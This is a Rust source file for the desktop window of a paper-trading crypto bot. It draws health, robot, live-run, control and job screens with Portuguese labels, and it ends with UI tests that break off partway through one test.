//! `cryptobot-app`: the desktop window. It reads files on background threads and draws
//! what was read. The only things it can change are in `controls`; it cannot sign or trade.

mod audit;
mod candles;
mod controls;
mod detail;
mod health;
mod jobs;
mod live_gate;
mod money;
mod monitor;
mod robots;
mod robots_screen;
mod system;
mod wallet;

use std::path::{Path, PathBuf};
use std::process::ExitCode;
use std::sync::mpsc::{self, Receiver, RecvTimeoutError, Sender};
use std::sync::{Arc, Mutex, PoisonError};
use std::time::{Duration, Instant};

use eframe::egui::{
    self, Align, Align2, Button, CentralPanel, Color32, CornerRadius, FontId, Frame, Layout,
    Margin, Panel, RichText, Role, ScrollArea, Sense, Stroke, Theme, Ui, WidgetInfo, vec2,
};
use exec::{Clock, SystemClock};
use store::{PartCache, Store};

use audit::Trade;
use controls::{Action, Outcome, StopFlag};
use health::{AlertLine, Check, Snapshot, State};
use money::{Amounts, Currency, Rates};
use monitor::Chart;
use robots::Robot;
use system::System;

/// A reading costs a few file checks and two short commands.
const READ_EVERY: Duration = Duration::from_secs(2);
/// Ages move by the second. This desktop draws in software, so nothing repaints faster.
const REPAINT_EVERY: Duration = Duration::from_secs(1);
/// Every pointer move asks for a frame and each one costs tens of milliseconds of CPU: at
/// most 16 a second. Input that arrives in between is handled by the next frame.
const FRAME_AT_LEAST: Duration = Duration::from_millis(60);
/// A reading older than this means the reader is stuck and the cards may be wrong.
const STUCK_MS: i64 = 30_000;

const PANEL: Color32 = Color32::from_rgb(16, 20, 26);
const SIDE: Color32 = Color32::from_rgb(20, 25, 33);
const CARD: Color32 = Color32::from_rgb(25, 31, 40);
const EDGE: Color32 = Color32::from_rgb(42, 51, 64);
const TEXT: Color32 = Color32::from_rgb(226, 232, 240);
const MUTED: Color32 = Color32::from_rgb(151, 162, 177);
const MINT: Color32 = Color32::from_rgb(127, 226, 195);
const AMBER: Color32 = Color32::from_rgb(240, 190, 90);
const RED: Color32 = Color32::from_rgb(245, 125, 125);

/// Minimum card height of each row of the health screen; the last one lists the alerts.
const CARD_HEIGHTS: [f32; 3] = [82.0, 82.0, 142.0];
const GAP: f32 = 14.0;

#[derive(Debug, Clone, Copy, Default, PartialEq)]
enum Screen {
    #[default]
    Robots,
    /// One candle robot, opened from its card.
    Robot(&'static Robot),
    Health,
    /// The run of new coins, opened from its card.
    Live,
    Controls,
    Jobs,
}

/// What the user chose; everything else on screen comes from the last reading.
#[derive(Default)]
struct View {
    screen: Screen,
    live: monitor::View,
    controls: controls::View,
    jobs: jobs::View,
    robot: robots_screen::View,
    /// What the user asked amounts to be in; lost when the window closes.
    currency: Currency,
    /// When the first frame was drawn: without a reading, its age is counted from here.
    opened_ms: Option<i64>,
}

fn main() -> ExitCode {
    match start() {
        Ok(()) => ExitCode::SUCCESS,
        Err(e) => {
            eprintln!("cryptobot-app: {e}");
            ExitCode::FAILURE
        }
    }
}

fn start() -> Result<(), String> {
    let root = Store::default_root().map_err(|e| e.to_string())?;
    run(system::Host, gate_files(root), options())
}

fn options() -> eframe::NativeOptions {
    eframe::NativeOptions {
        viewport: egui::ViewportBuilder::default()
            .with_app_id("cryptobot-app")
            .with_inner_size([1280.0, 800.0])
            .with_min_inner_size([960.0, 600.0]),
        ..Default::default()
    }
}

/// The window over `system`. Only a test passes another one than the machine's.
fn run<S: System + Clone + Send + 'static>(
    system: S,
    files: live_gate::Files,
    options: eframe::NativeOptions,
) -> Result<(), String> {
    eframe::run_native(
        "cryptobot",
        options,
        Box::new(move |cc| {
            theme(&cc.egui_ctx);
            Ok(Box::new(App::new(system, files, cc.egui_ctx.clone())))
        }),
    )
    .map_err(|e| e.to_string())
}

/// The gate reads the repository this binary was built from: the window runs on the
/// machine that builds it.
fn gate_files(data: PathBuf) -> live_gate::Files {
    let home = std::env::var_os("HOME").unwrap_or_default();
    live_gate::Files {
        repo: Path::new(env!("CARGO_MANIFEST_DIR")).join("../.."),
        data,
        keystore: Path::new(&home).join(".config/cryptobot/keystore/wallet.keystore.json"),
    }
}

/// A thread that reads the machine every `READ_EVERY`, and at once when woken.
fn reader_thread<S: System + Send + 'static>(
    mut reader: system::Reader<S>,
    latest: Arc<Mutex<Option<Snapshot>>>,
) -> Sender<()> {
    // An action wakes the reader, so the screen catches up with it at once.
    let (wake, woken) = mpsc::channel::<()>();
    std::thread::spawn(move || {
        loop {
            let snapshot = reader.read(SystemClock.now_ms());
            *latest.lock().unwrap_or_else(PoisonError::into_inner) = Some(snapshot);
            // The first reading of the prices goes on between snapshots.
            if reader.read_prices() {
                continue;
            }
            if woken.recv_timeout(READ_EVERY) == Err(RecvTimeoutError::Disconnected) {
                std::thread::sleep(READ_EVERY);
            }
        }
    });
    wake
}

/// A thread that runs the service actions one at a time.
fn action_worker<S: System + Send + 'static>(
    system: S,
    wake: Sender<()>,
    ctx: egui::Context,
) -> (Sender<Action>, Receiver<Outcome>) {
    let (actions, inbox) = mpsc::channel::<Action>();
    let (done, outcomes) = mpsc::channel();
    std::thread::spawn(move || {
        while let Ok(action) = inbox.recv() {
            let Some(outcome) = controls::perform(&system, action, SystemClock.now_ms()) else {
                continue;
            };
            // Both receivers live as long as the window.
            let _ = done.send(outcome);
            let _ = wake.send(());
            ctx.request_repaint();
        }
    });
    (actions, outcomes)
}

/// A thread that runs the job actions one at a time, so a slow `systemctl` never freezes a
/// frame and closing the window writes nothing of its own.
fn job_worker<S: System + Send + 'static>(
    system: S,
    wake: Sender<()>,
    ctx: egui::Context,
    config: jobs::Config,
) -> (Sender<jobs::Action>, Receiver<jobs::Outcome>) {
    let (actions, inbox) = mpsc::channel::<jobs::Action>();
    let (done, outcomes) = mpsc::channel();
    std::thread::spawn(move || {
        while let Ok(action) = inbox.recv() {
            let outcome = jobs::perform(&system, &config, action);
            let _ = done.send(outcome);
            let _ = wake.send(());
            ctx.request_repaint();
        }
    });
    (actions, outcomes)
}

type ChartSlot = Arc<Mutex<Option<Arc<Chart>>>>;

/// A thread that reads one trade's prices when asked, and another that then looks up the
/// token's decimals, which takes seconds: the price does not wait for it. In both the newest
/// request wins.
fn chart_loader(root: PathBuf, slot: ChartSlot, ctx: egui::Context) -> Sender<Trade> {
    let (requests, inbox) = mpsc::channel::<Trade>();
    let decimals = decimals_loader(root.clone(), Arc::clone(&slot), ctx.clone());
    std::thread::spawn(move || {
        let cache = PartCache::default();
        while let Ok(mut trade) = inbox.recv() {
            while let Ok(newer) = inbox.try_recv() {
                trade = newer;
            }
            let started = Instant::now();
            let data = system::pair_syncs(&root, &cache, &trade.pair, monitor::window(&trade))
                .and_then(|events| monitor::chart_data(&events, &trade));
            eprintln!(
                "chart of {}: {} price points in {:?}",
                trade.pair,
                data.as_ref().map_or(0, |d| d.price.len()),
                started.elapsed()
            );
            *slot.lock().unwrap_or_else(PoisonError::into_inner) = Some(Arc::new(Chart {
                key: monitor::key(&trade),
                data,
                decimals: None,
            }));
            ctx.request_repaint();
            // Lives as long as this thread.
            let _ = decimals.send(trade);
        }
    });
    requests
}

fn decimals_loader(root: PathBuf, slot: ChartSlot, ctx: egui::Context) -> Sender<Trade> {
    let (requests, inbox) = mpsc::channel::<Trade>();
    std::thread::spawn(move || {
        let cache = PartCache::default();
        while let Ok(mut trade) = inbox.recv() {
            while let Ok(newer) = inbox.try_recv() {
                trade = newer;
            }
            let started = Instant::now();
            let decimals = system::token_decimals(&root, &cache, &trade.token, trade.buy.at_ms);
            eprintln!(
                "decimals of {}: {decimals:?} in {:?}",
                trade.token,
                started.elapsed()
            );
            let mut slot = slot.lock().unwrap_or_else(PoisonError::into_inner);
            // Another trade may be on screen by now.
            if let Some(chart) = slot.as_mut().filter(|c| c.key == monitor::key(&trade)) {
                Arc::make_mut(chart).decimals = Some(decimals);
            }
            drop(slot);
            ctx.request_repaint();
        }
    });
    requests
}

struct App {
    latest: Arc<Mutex<Option<Snapshot>>>,
    chart: ChartSlot,
    requests: Sender<Trade>,
    stop: StopFlag,
    /// Where `wallet.jsonl` is.
    paper: PathBuf,
    wake: Sender<()>,
    actions: Sender<Action>,
    outcomes: Receiver<Outcome>,
    job_actions: Sender<jobs::Action>,
    job_outcomes: Receiver<jobs::Outcome>,
    last_frame: Instant,
    view: View,
}

impl App {
    /// The window's state and the threads that feed it.
    fn new<S: System + Clone + Send + 'static>(
        system: S,
        files: live_gate::Files,
        ctx: egui::Context,
    ) -> Self {
        let root = files.data.clone();
        let paper = root.join("paper");
        let stop = StopFlag::new(&root, &files.repo);
        let job_config = jobs::Config::beside_app(root.clone(), files.repo.clone());
        let view = View {
            controls: controls::View {
                data: root.clone(),
                other_data: Store::home_root().is_none_or(|home| home != root),
                ..controls::View::default()
            },
            jobs: jobs::View {
                config: job_config.clone(),
                ..jobs::View::default()
            },
            ..View::default()
        };
        let latest = Arc::new(Mutex::new(None));
        let reader = system::Reader::new(system.clone(), files);
        let wake = reader_thread(reader, Arc::clone(&latest));
        let chart = Arc::default();
        let (actions, outcomes) = action_worker(system.clone(), wake.clone(), ctx.clone());
        let (job_actions, job_outcomes) = job_worker(system, wake.clone(), ctx.clone(), job_config);
        let requests = chart_loader(root, Arc::clone(&chart), ctx);
        Self {
            latest,
            chart,
            requests,
            paper,
            stop,
            wake,
            actions,
            outcomes,
            job_actions,
            job_outcomes,
            last_frame: Instant::now(),
            view,
        }
    }

    /// One frame: what was read, the drawing, then what the clicks asked for.
    fn frame(&mut self, ui: &mut Ui, now_ms: i64) {
        while let Ok(outcome) = self.outcomes.try_recv() {
            self.view.controls.busy = None;
            self.view.controls.outcome = Some(outcome);
        }
        while let Ok(outcome) = self.job_outcomes.try_recv() {
            self.view.jobs.finish(outcome);
        }
        let mut snapshot = self
            .latest
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .clone();
        // The flag is one small file: read here, so a stuck reading cannot show an old one.
        let paused = self.stop.is_set();
        self.view.controls.flag_is(paused);
        if let Some(snapshot) = &mut snapshot {
            snapshot.buys_paused = paused;
        }
        let chart = self
            .chart
            .lock()
            .unwrap_or_else(PoisonError::into_inner)
            .clone();
        draw(
            ui,
            snapshot.as_ref(),
            &mut self.view,
            chart.as_deref(),
            now_ms,
        );
        if let Some(wallet) = self.view.live.wallet.take() {
            // One short line: written here, so two clicks keep their order.
            // Beside the run on screen.
            let folder = if self.view.live.proof {
                self.paper.with_file_name(system::PROOF_DIR)
            } else {
                self.paper.clone()
            };
            let written = wallet::append(&folder, now_ms, wallet);
            self.view.live.wallet_outcome = Some(Outcome {
                ok: written.is_ok(),
                text: written.map_or_else(
                    |e| format!("A carteira não foi salva: {e}"),
                    |()| "Carteira salva.".to_owned(),
                ),
            });
            let _ = self.wake.send(());
            ui.ctx().request_repaint();
        }
        if let Some(trade) = self.view.live.wanted.take() {
            // The loader lives as long as the window.
            let _ = self.requests.send(trade);
        }
        for action in std::mem::take(&mut self.view.controls.requests) {
            match action {
                Action::Pause | Action::Resume => {
                    // Here and now, on the window's thread: see `controls::StopFlag`.
                    let pause = action == Action::Pause;
                    self.view.controls.pressed = Some(self.stop.press(pause, now_ms));
                }
                Action::PauseRobot(robot) => {
                    self.tell(robot, action, robots::Command::Pause, now_ms);
                }
                Action::ResumeRobot(robot) => {
                    self.tell(robot, action, robots::Command::Resume, now_ms);
                }
                Action::Reset(robot, start) => {
                    self.tell(robot, action, robots::Command::Reset(start), now_ms);
                }
                _ => {
                    // So does the worker.
                    let _ = self.actions.send(action);
                    continue;
                }
            }
            let _ = self.wake.send(());
            ui.ctx().request_repaint();
        }
        for action in std::mem::take(&mut self.view.jobs.requests) {
            let _ = self.job_actions.send(action);
        }
    }

    /// Writes `command` where the candle robot reads it: one short line, like a pause.
    fn tell(&mut self, robot: &Robot, action: Action, command: robots::Command, now_ms: i64) {
        let folder = self.paper.with_file_name("robots").join(robot.id);
        let written = robots::ask(&folder, now_ms, command);
        self.view.controls.written = Some(Outcome {
            ok: written.is_ok(),
            text: written.map_or_else(
                |e| format!("{}: o pedido não foi salvo: {e}", robot.name),
                |()| action.done(),
            ),
        });
    }
}

impl eframe::App for App {
    fn ui(&mut self, ui: &mut Ui, _frame: &mut eframe::Frame) {
        if let Some(wait) = FRAME_AT_LEAST.checked_sub(self.last_frame.elapsed()) {
            std::thread::sleep(wait);
        }
        self.last_frame = Instant::now();
        self.frame(ui, SystemClock.now_ms());
        ui.ctx().request_repaint_after(REPAINT_EVERY);
    }
}

fn theme(ctx: &egui::Context) {
    ctx.set_theme(Theme::Dark);
    ctx.style_mut_of(Theme::Dark, |s| {
        s.spacing.item_spacing = vec2(10.0, 8.0);
        s.spacing.button_padding = vec2(12.0, 8.0);
        s.visuals.panel_fill = PANEL;
        s.visuals.window_fill = CARD;
        s.visuals.selection.bg_fill = Color32::from_rgb(35, 74, 68);
        s.visuals.selection.stroke = Stroke::new(1.0, MINT);
        s.interaction.selectable_labels = false;
    });
}

fn color(state: State) -> Color32 {
    match state {
        State::Ok => MINT,
        State::Unknown => MUTED,
        State::Warn => AMBER,
        State::Problem => RED,
    }
}

fn muted(text: impl Into<String>) -> RichText {
    RichText::new(text).color(MUTED).size(13.0)
}

/// Painted, not typed: egui's default fonts have no check or warning glyph. Each state has
/// its own mark, and the word is always beside it.
fn state_icon(ui: &mut Ui, state: State) {
    let (rect, _) = ui.allocate_exact_size(vec2(15.0, 15.0), Sense::hover());
    let center = rect.center();
    let at = |x: f32, y: f32| center + vec2(x, y);
    let painter = ui.painter();
    painter.circle_filled(center, 7.5, color(state));
    let ink = Stroke::new(1.8, PANEL);
    match state {
        State::Ok => {
            painter.line(vec![at(-3.8, 0.2), at(-1.0, 3.0), at(3.8, -2.8)], ink);
        }
        State::Warn => {
            painter.line_segment([at(0.0, -4.2), at(0.0, 1.0)], ink);
            painter.circle_filled(at(0.0, 3.8), 1.2, PANEL);
        }
        State::Problem => {
            painter.line_segment([at(-3.0, -3.0), at(3.0, 3.0)], ink);
            painter.line_segment([at(-3.0, 3.0), at(3.0, -3.0)], ink);
        }
        State::Unknown => {
            let font = FontId::proportional(12.0);
            painter.text(center, Align2::CENTER_CENTER, "?", font, PANEL);
        }
    }
}

fn draw(
    ui: &mut Ui,
    snapshot: Option<&Snapshot>,
    view: &mut View,
    chart: Option<&Chart>,
    now_ms: i64,
) {
    let side = Frame::new().fill(SIDE).inner_margin(Margin::same(14));
    Panel::left("nav")
        .exact_size(196.0)
        .resizable(false)
        .frame(side)
        .show(ui, |ui| navigation(ui, &mut view.screen));
    let bar = Frame::new()
        .fill(SIDE)
        .inner_margin(Margin::symmetric(20, 12));
    Panel::top("bar").frame(bar).show(ui, |ui| {
        let opened_ms = *view.opened_ms.get_or_insert(now_ms);
        let read_ms = snapshot.map_or(opened_ms, |s| s.read_ms);
        top_bar(ui, snapshot, view.screen, &mut view.currency, now_ms);
        stuck_line(ui, now_ms.saturating_sub(read_ms));
    });
    let body = Frame::new().fill(PANEL).inner_margin(Margin::same(20));
    CentralPanel::default()
        .frame(body)
        .show(ui, |ui| match view.screen {
            Screen::Robots => robots_screen::screen(ui, snapshot, view, now_ms),
            Screen::Robot(robot) => {
                robots_screen::robot_screen(ui, robot, snapshot, view, now_ms);
            }
            Screen::Health => {
                ScrollArea::vertical()
                    .auto_shrink(false)
                    .show(ui, |ui| health_screen(ui, snapshot, now_ms));
            }
            // Its lists scroll on their own, so the page does not.
            Screen::Live => monitor::screen(ui, snapshot, view, chart, now_ms),
            Screen::Controls => {
                ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                    controls::screen(ui, snapshot, &mut view.controls, now_ms);
                });
            }
            Screen::Jobs => {
                ScrollArea::vertical().auto_shrink(false).show(ui, |ui| {
                    jobs::screen(ui, snapshot, &mut view.jobs, now_ms);
                });
            }
        });
    controls::confirm(ui.ctx(), snapshot, &mut view.controls, now_ms);
}

fn card_frame(edge: Color32) -> Frame {
    Frame::new()
        .fill(CARD)
        .stroke(Stroke::new(1.0, edge))
        .corner_radius(CornerRadius::same(10))
        .inner_margin(Margin::same(12))
}

fn navigation(ui: &mut Ui, screen: &mut Screen) {
    ui.label(RichText::new("cryptobot").size(20.0).strong().color(TEXT));
    ui.add_space(14.0);
    let width = ui.available_width();
    let item = |label: &str| {
        Button::new(RichText::new(label).size(15.0))
            .min_size(vec2(width, 36.0))
            .right_text("")
    };
    let robots = matches!(*screen, Screen::Robots | Screen::Robot(_) | Screen::Live);
    for (target, label, here) in [
        (Screen::Robots, "Robôs", robots),
        (Screen::Health, "Saúde", *screen == Screen::Health),
        (Screen::Controls, "Controles", *screen == Screen::Controls),
        (Screen::Jobs, "Trabalhos", *screen == Screen::Jobs),
    ] {
        if ui.add(item(label).selected(here)).clicked() {
            *screen = target;
        }
    }
}

fn top_bar(
    ui: &mut Ui,
    snapshot: Option<&Snapshot>,
    screen: Screen,
    currency: &mut Currency,
    now_ms: i64,
) {
    let run = snapshot.and_then(|s| s.run.as_ref());
    // The state, the age and the exposure are of the run of new coins alone.
    let every_robot = matches!(screen, Screen::Robots | Screen::Robot(_));
    ui.horizontal(|ui| {
        // Only paper runs exist; any other mode in a status file is shown as written.
        let mode = match run.map(|r| r.mode.as_str()) {
            None | Some("paper") => "DINHEIRO FICTÍCIO".to_owned(),
            Some(other) => format!("MODO: {other}"),
        };
        Frame::new()
            .stroke(Stroke::new(1.0, AMBER))
            .corner_radius(CornerRadius::same(6))
            .inner_margin(Margin::symmetric(10, 4))
            .show(ui, |ui| {
                ui.label(RichText::new(mode).color(AMBER).strong().size(13.0));
            });
        if !every_robot {
            ui.add_space(14.0);
            let (state, word) = snapshot.map_or((State::Unknown, "lendo…"), |s| {
                health::run_state(s, now_ms)
            });
            ui.label(muted("Moedas novas"));
            state_icon(ui, state);
            ui.label(RichText::new(word).color(color(state)).size(15.0));
            if let Some(s) = snapshot {
                ui.add_space(14.0);
                freshness(ui, s, now_ms);
            }
        }
        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
            let amounts = snapshot.and_then(|s| s.amounts.as_deref());
            // Candle robots are in USDT: their screens can always be.
            let usable = every_robot || amounts.is_none_or(|a| a.rates == Rates::Ready);
            currency_selector(ui, currency, usable);
            ui.label(muted("Moeda"));
            if every_robot {
                return;
            }
            ui.add_space(18.0);
            let now = snapshot
                .and_then(|s| Some((s.ledger.as_deref()?, s.amounts.as_deref()?)))
                .map_or_else(
                    || "Agora · sem dados".to_owned(),
                    |(ledger, amounts)| exposure(ledger, amounts, amounts.shown(*currency)),
                );
            // While it replays, the positions are those of a past moment: not "now".
            if snapshot.is_none_or(|s| s.rebuild.is_none()) {
                // Cut short where the left side needs the room, never drawn over it.
                let now = RichText::new(now).color(TEXT).size(14.0);
                ui.add(egui::Label::new(now).truncate());
            }
        });
    });
}

/// What is true at this instant: the open positions, at what they cost.
fn exposure(ledger: &audit::Ledger, amounts: &Amounts, currency: Currency) -> String {
    let positions = match ledger.book.positions().count() {
        0 => return "Agora · nenhuma posição aberta".to_owned(),
        1 => "1 posição aberta".to_owned(),
        n => format!("{n} posições abertas"),
    };
    let spent = money::named(amounts.invested, currency).replace('+', "");
    format!("Agora · {positions} · {spent} investidos na entrada")
}

/// How old the newest event is, amber when the health screen would call it late.
fn freshness(ui: &mut Ui, snapshot: &Snapshot, now_ms: i64) {
    let late = health::newest_event(snapshot, now_ms).state != State::Ok;
    let age = |ms: i64| health::duration(now_ms.saturating_sub(ms));
    let text = if let Some(since) = health::collector_restart(snapshot, now_ms) {
        format!("Coletor reiniciando há {}", age(since))
    } else {
        snapshot.newest_event_ms.map_or_else(
            || "Sem dados de mercado".to_owned(),
            |ms| format!("Dados há {}", age(ms)),
        )
    };
    let color = if late { AMBER } else { MUTED };
    ui.label(RichText::new(text).color(color).size(13.0));
}

/// Two joined choices; the chosen one is filled and checked, and neither changes size.
fn currency_selector(ui: &mut Ui, currency: &mut Currency, usdt_ready: bool) {
    let size = vec2(72.0, 28.0);
    let whole = vec2(size.x * 2.0, size.y);
    ui.allocate_ui_with_layout(whole, Layout::left_to_right(Align::Center), |ui| {
        ui.spacing_mut().item_spacing.x = 0.0;
        for choice in [Currency::Usdt, Currency::Bnb] {
            let enabled = choice == Currency::Bnb || usdt_ready;
            let chosen = choice == if usdt_ready { *currency } else { Currency::Bnb };
            let sense = if enabled {
                Sense::click()
            } else {
                Sense::hover()
            };
            let (rect, mut response) = ui.allocate_exact_size(size, sense);
            if !enabled {
                response = response.on_hover_text("Sem preço do BNB: só há valores em BNB.");
            }
            response.widget_info(|| {
                WidgetInfo::selected(Role::RadioButton, enabled, chosen, choice.name())
            });
            if response.clicked() {
                *currency = choice;
            }
            let (left, right) = if choice == Currency::Usdt {
                (6, 0)
            } else {
                (0, 6)
            };
            let corners = CornerRadius {
                nw: left,
                sw: left,
                ne: right,
                se: right,
            };
            let fill = if chosen {
                ui.visuals().selection.bg_fill
            } else {
                CARD
            };
            let painter = ui.painter();
            let edge = Stroke::new(1.0, if chosen { MINT } else { MUTED });
            painter.rect(rect, corners, fill, edge, egui::StrokeKind::Inside);
            let ink = match (chosen, enabled) {
                (true, _) => TEXT,
                (false, true) => MUTED,
                (false, false) => MUTED.gamma_multiply(0.5),
            };
            let font = FontId::proportional(13.0);
            let place = rect.center() + vec2(7.0, 0.0);
            painter.text(place, Align2::CENTER_CENTER, choice.name(), font, ink);
            if chosen {
                let at = |x: f32, y: f32| rect.left_center() + vec2(x, y);
                let tick = vec![at(10.0, 0.0), at(13.0, 3.5), at(19.0, -3.5)];
                painter.line(tick, Stroke::new(1.8, MINT));
            }
            if response.has_focus() {
                let ring = Stroke::new(2.0, TEXT);
                painter.rect_stroke(rect.expand(2.0), corners, ring, egui::StrokeKind::Outside);
            }
        }
    });
}

/// On every screen: what is shown may no longer be so.
fn stuck_line(ui: &mut Ui, stuck_ms: i64) {
    if stuck_ms <= STUCK_MS {
        return;
    }
    let text = format!(
        "A leitura travou há {}: a tela pode estar desatualizada.",
        health::duration(stuck_ms)
    );
    ui.horizontal(|ui| {
        state_icon(ui, State::Warn);
        ui.label(RichText::new(text).color(AMBER));
    });
}

fn health_screen(ui: &mut Ui, snapshot: Option<&Snapshot>, now_ms: i64) {
    ui.label(RichText::new("Saúde").size(24.0).strong().color(TEXT));
    let Some(snapshot) = snapshot else {
        ui.label(muted("Lendo os dados…"));
        return;
    };
    let checks = health::checks(snapshot, now_ms);
    // An old reading is not summed up as if it were the machine now.
    if now_ms.saturating_sub(snapshot.read_ms) <= STUCK_MS {
        ui.label(summary(&checks));
    }
    ui.add_space(6.0);
    ui.spacing_mut().item_spacing = vec2(GAP, GAP);
    for (row, height) in checks.chunks(3).zip(CARD_HEIGHTS) {
        ui.columns(3, |columns| {
            for (ui, check) in columns.iter_mut().zip(row) {
                // Columns are justified, which would stretch the spaces in wrapped text.
                ui.with_layout(Layout::top_down(Align::Min), |ui| {
                    card(ui, check, snapshot, height, now_ms);
                });
            }
        });
    }
}

/// The line under the title: which cards need the user, by name.
fn summary(checks: &[Check]) -> RichText {
    let parts: Vec<String> = [
        (State::Problem, "Problema"),
        (State::Warn, "Atenção"),
        (State::Unknown, "Sem dados"),
    ]
    .into_iter()
    .filter_map(|(state, word)| {
        let names: Vec<&str> = checks
            .iter()
            .filter(|c| c.state == state)
            .map(|c| c.name)
            .collect();
        (!names.is_empty()).then(|| format!("{word}: {}", names.join(", ")))
    })
    .collect();
    let worst = checks.iter().map(|c| c.state).max().unwrap_or(State::Ok);
    let text = if parts.is_empty() {
        "Tudo em ordem.".to_owned()
    } else {
        format!("{}.", parts.join(" · "))
    };
    RichText::new(text).color(color(worst)).size(14.0)
}

fn card(ui: &mut Ui, check: &Check, snapshot: &Snapshot, height: f32, now_ms: i64) {
    let tint = color(check.state);
    let edge = if check.state >= State::Warn {
        tint.gamma_multiply(0.6)
    } else {
        EDGE
    };
    card_frame(edge).show(ui, |ui| {
        ui.set_width(ui.available_width());
        ui.set_min_height(height);
        ui.spacing_mut().item_spacing = vec2(8.0, 4.0);
        ui.horizontal(|ui| {
            ui.label(muted(check.name));
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let word = RichText::new(check.state.word()).color(tint);
                ui.label(word.strong().size(13.0));
                state_icon(ui, check.state);
            });
        });
        ui.label(RichText::new(&check.value).color(TEXT).size(22.0));
        if !check.reason.is_empty() {
            ui.label(muted(check.reason.clone()));
        }
        if check.name == "Últimos avisos" {
            alert_list(ui, snapshot, now_ms);
        }
    });
}

fn alert_list(ui: &mut Ui, snapshot: &Snapshot, now_ms: i64) {
    let (recent, older): (Vec<_>, Vec<_>) = snapshot
        .alerts
        .iter()
        .flatten()
        .rev()
        .partition(|a| health::is_recent(a, now_ms));
    for (heading, alerts) in [("Na última hora", recent), ("Antes", older)] {
        if !alerts.is_empty() {
            ui.label(muted(heading));
        }
        for alert in alerts {
            alert_line(ui, alert);
        }
    }
}

fn alert_line(ui: &mut Ui, alert: &AlertLine) {
    let times = match alert.count {
        1 => String::new(),
        n => format!(" ({n}×)"),
    };
    let line = format!(
        "{} · {}{times}",
        health::when(alert.at_ms),
        health::alert_label(&alert.kind)
    );
    // The bot writes alerts in English; the original is kept one hover away.
    ui.label(RichText::new(line).color(TEXT).size(12.5))
        .on_hover_text(format!("Registro original: {}", alert.text));
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]
    use std::ffi::OsStr;

    use egui_kittest::Harness;
    use egui_kittest::kittest::{NodeT, Queryable};

    use super::*;
    use health::tests::{NOW, broken, healthy};

    fn render(snapshot: Snapshot) -> Harness<'static> {
        let mut view = View {
            screen: Screen::Health,
            ..View::default()
        };
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 800.0))
            .build_ui(move |ui| draw(ui, Some(&snapshot), &mut view, None, NOW));
        harness.run();
        harness
    }

    /// The live screen over the recorded run, at the size the desktop gives the window.
    fn live(differs_for_ms: Option<i64>) -> Harness<'static, View> {
        live_over(audit::tests::fixture(), differs_for_ms)
    }

    fn live_over(ledger: audit::Ledger, differs_for_ms: Option<i64>) -> Harness<'static, View> {
        let prices = priced(&ledger);
        live_priced(ledger, &prices, differs_for_ms)
    }

    /// 600 USDT per BNB at the instant of every amount the ledger holds.
    fn priced(ledger: &audit::Ledger) -> money::Prices {
        let settled = ledger.results.iter().map(|r| r.at_ms);
        let closed = ledger.trades.iter().map(|t| t.sell.at_ms);
        let entries = ledger
            .book
            .positions()
            .filter_map(|p| ledger.entry(&p.pair).map(|leg| leg.at_ms));
        let decided = ledger.decisions.iter().map(|d| d.at_ms);
        // The wallet's starting value is priced at the start of the run.
        let started = ledger.run.iter().map(|run| run.from_ms);
        settled
            .chain(started)
            .chain(closed)
            .chain(entries)
            .chain(decided)
            .map(|at| (at, 600.0))
            .collect()
    }

    fn live_snapshot(ledger: audit::Ledger, prices: &money::Prices) -> Snapshot {
        let mut snapshot = healthy();
        if let Some(run) = snapshot.run.as_mut() {
            run.day_start_ms = audit::tests::FIXTURE_DAY_START;
        }
        let all = money::convert(&ledger, Some(prices), money::Start::default(), None);
        snapshot.amounts = Some(Arc::new(all));
        let stored = wallet::Stored::default();
        snapshot.book = Some(Arc::new(wallet::book(&ledger, stored, Some(prices), None)));
        snapshot.ledger = Some(Arc::new(ledger));
        snapshot
    }

    /// The live screen at the size the desktop gives the window.
    fn live_screen(snapshot: Snapshot) -> Harness<'static, View> {
        let view = View {
            screen: Screen::Live,
            ..View::default()
        };
        let mut harness = Harness::builder()
            .with_size(vec2(1280.0, 750.0))
            .build_ui_state(
                move |ui, view| draw(ui, Some(&snapshot), view, None, NOW),
                view,
            );
        harness.run();
        harness
    }

    fn live_priced(
        ledger: audit::Ledger,
        prices: &money::Prices,
        differs_for_ms: Option<i64>,
    ) -> Harness<'static, View> {
        let mut snapshot = live_snapshot(ledger, prices);
        snapshot.total_differs_since = differs_for_ms.map(|ms| NOW - ms);
        live_screen(snapshot)
    }

    fn tab(screen: &mut Harness<'_, View>, name: &str) {
        screen.get_by_label_contains(name).click();
        screen.run();
    }

    fn open_newest_trade(screen: &mut Harness<'_, View>) {
        screen
            .get_all_by_label_contains("Ver detalhes do trade")
            .next()
            .unwrap()
            .click();
        screen.run();
    }

    /// Every label, value and hover-free text on screen.
    fn texts(screen: &Harness<'_, View>) -> Vec<String> {
        screen
            .root()
            .children_recursive()
            .filter_map(|node| {
                let node = node.accesskit_node();
                node.label().or_else(|| node.value())
            })
            .collect()
    }

    /// An amount of `unit`: a figure followed by it, or a header naming it.
    fn amounts_in(texts: &[String], unit: &str) -> usize {
        let named = format!(" {unit}");
        let head = format!("({unit})");
        texts
            .iter()
            .filter(|t| !t.starts_with("1 BNB = "))
            .filter(|t| {
                t.contains(&head)
                    || t.match_indices(&named)
                        .any(|(i, _)| t[..i].ends_with(|c: char| c.is_ascii_digit()))
            })
            .count()
    }

    #[test]
    fn gains_losses_and_what_is_left_add_up_in_usdt() {
        let mut ledger = audit::tests::fixture();
        // Gas of an order that bought nothing: 0.0003 BNB, 0.18 USDT.
        let last = ledger.results.last().unwrap().at_ms;
        ledger
            .results
            .push(audit::tests::settled(last, -300_000_000_000_000));

        let screen = live_over(ledger, None);

        screen.get_by_label("+6,04 USDT");
        screen.get_by_label("-13,03 USDT");
        screen.get_by_label("-6,99 USDT");
        screen.get_by_label("Prejuízo líquido");
    }

    #[test]
    fn the_live_screen_lists_the_run_and_opens_a_trade() {
        let mut screen = live(None);
        let trades = audit::tests::fixture().trades;

        // The bot's day is pinned: +0,00571 BNB at 600.
        screen.get_by_label("Dia do robô");
        // The run as a whole lost; only the last day gained.
        screen.get_by_label("Prejuízo líquido");
        // Once: the current day is not repeated among the earlier ones.
        screen.get_by_label("+3,43 USDT");
        tab(&mut screen, "Trades fechados");
        let newest = trades.last().unwrap();
        open_newest_trade(&mut screen);

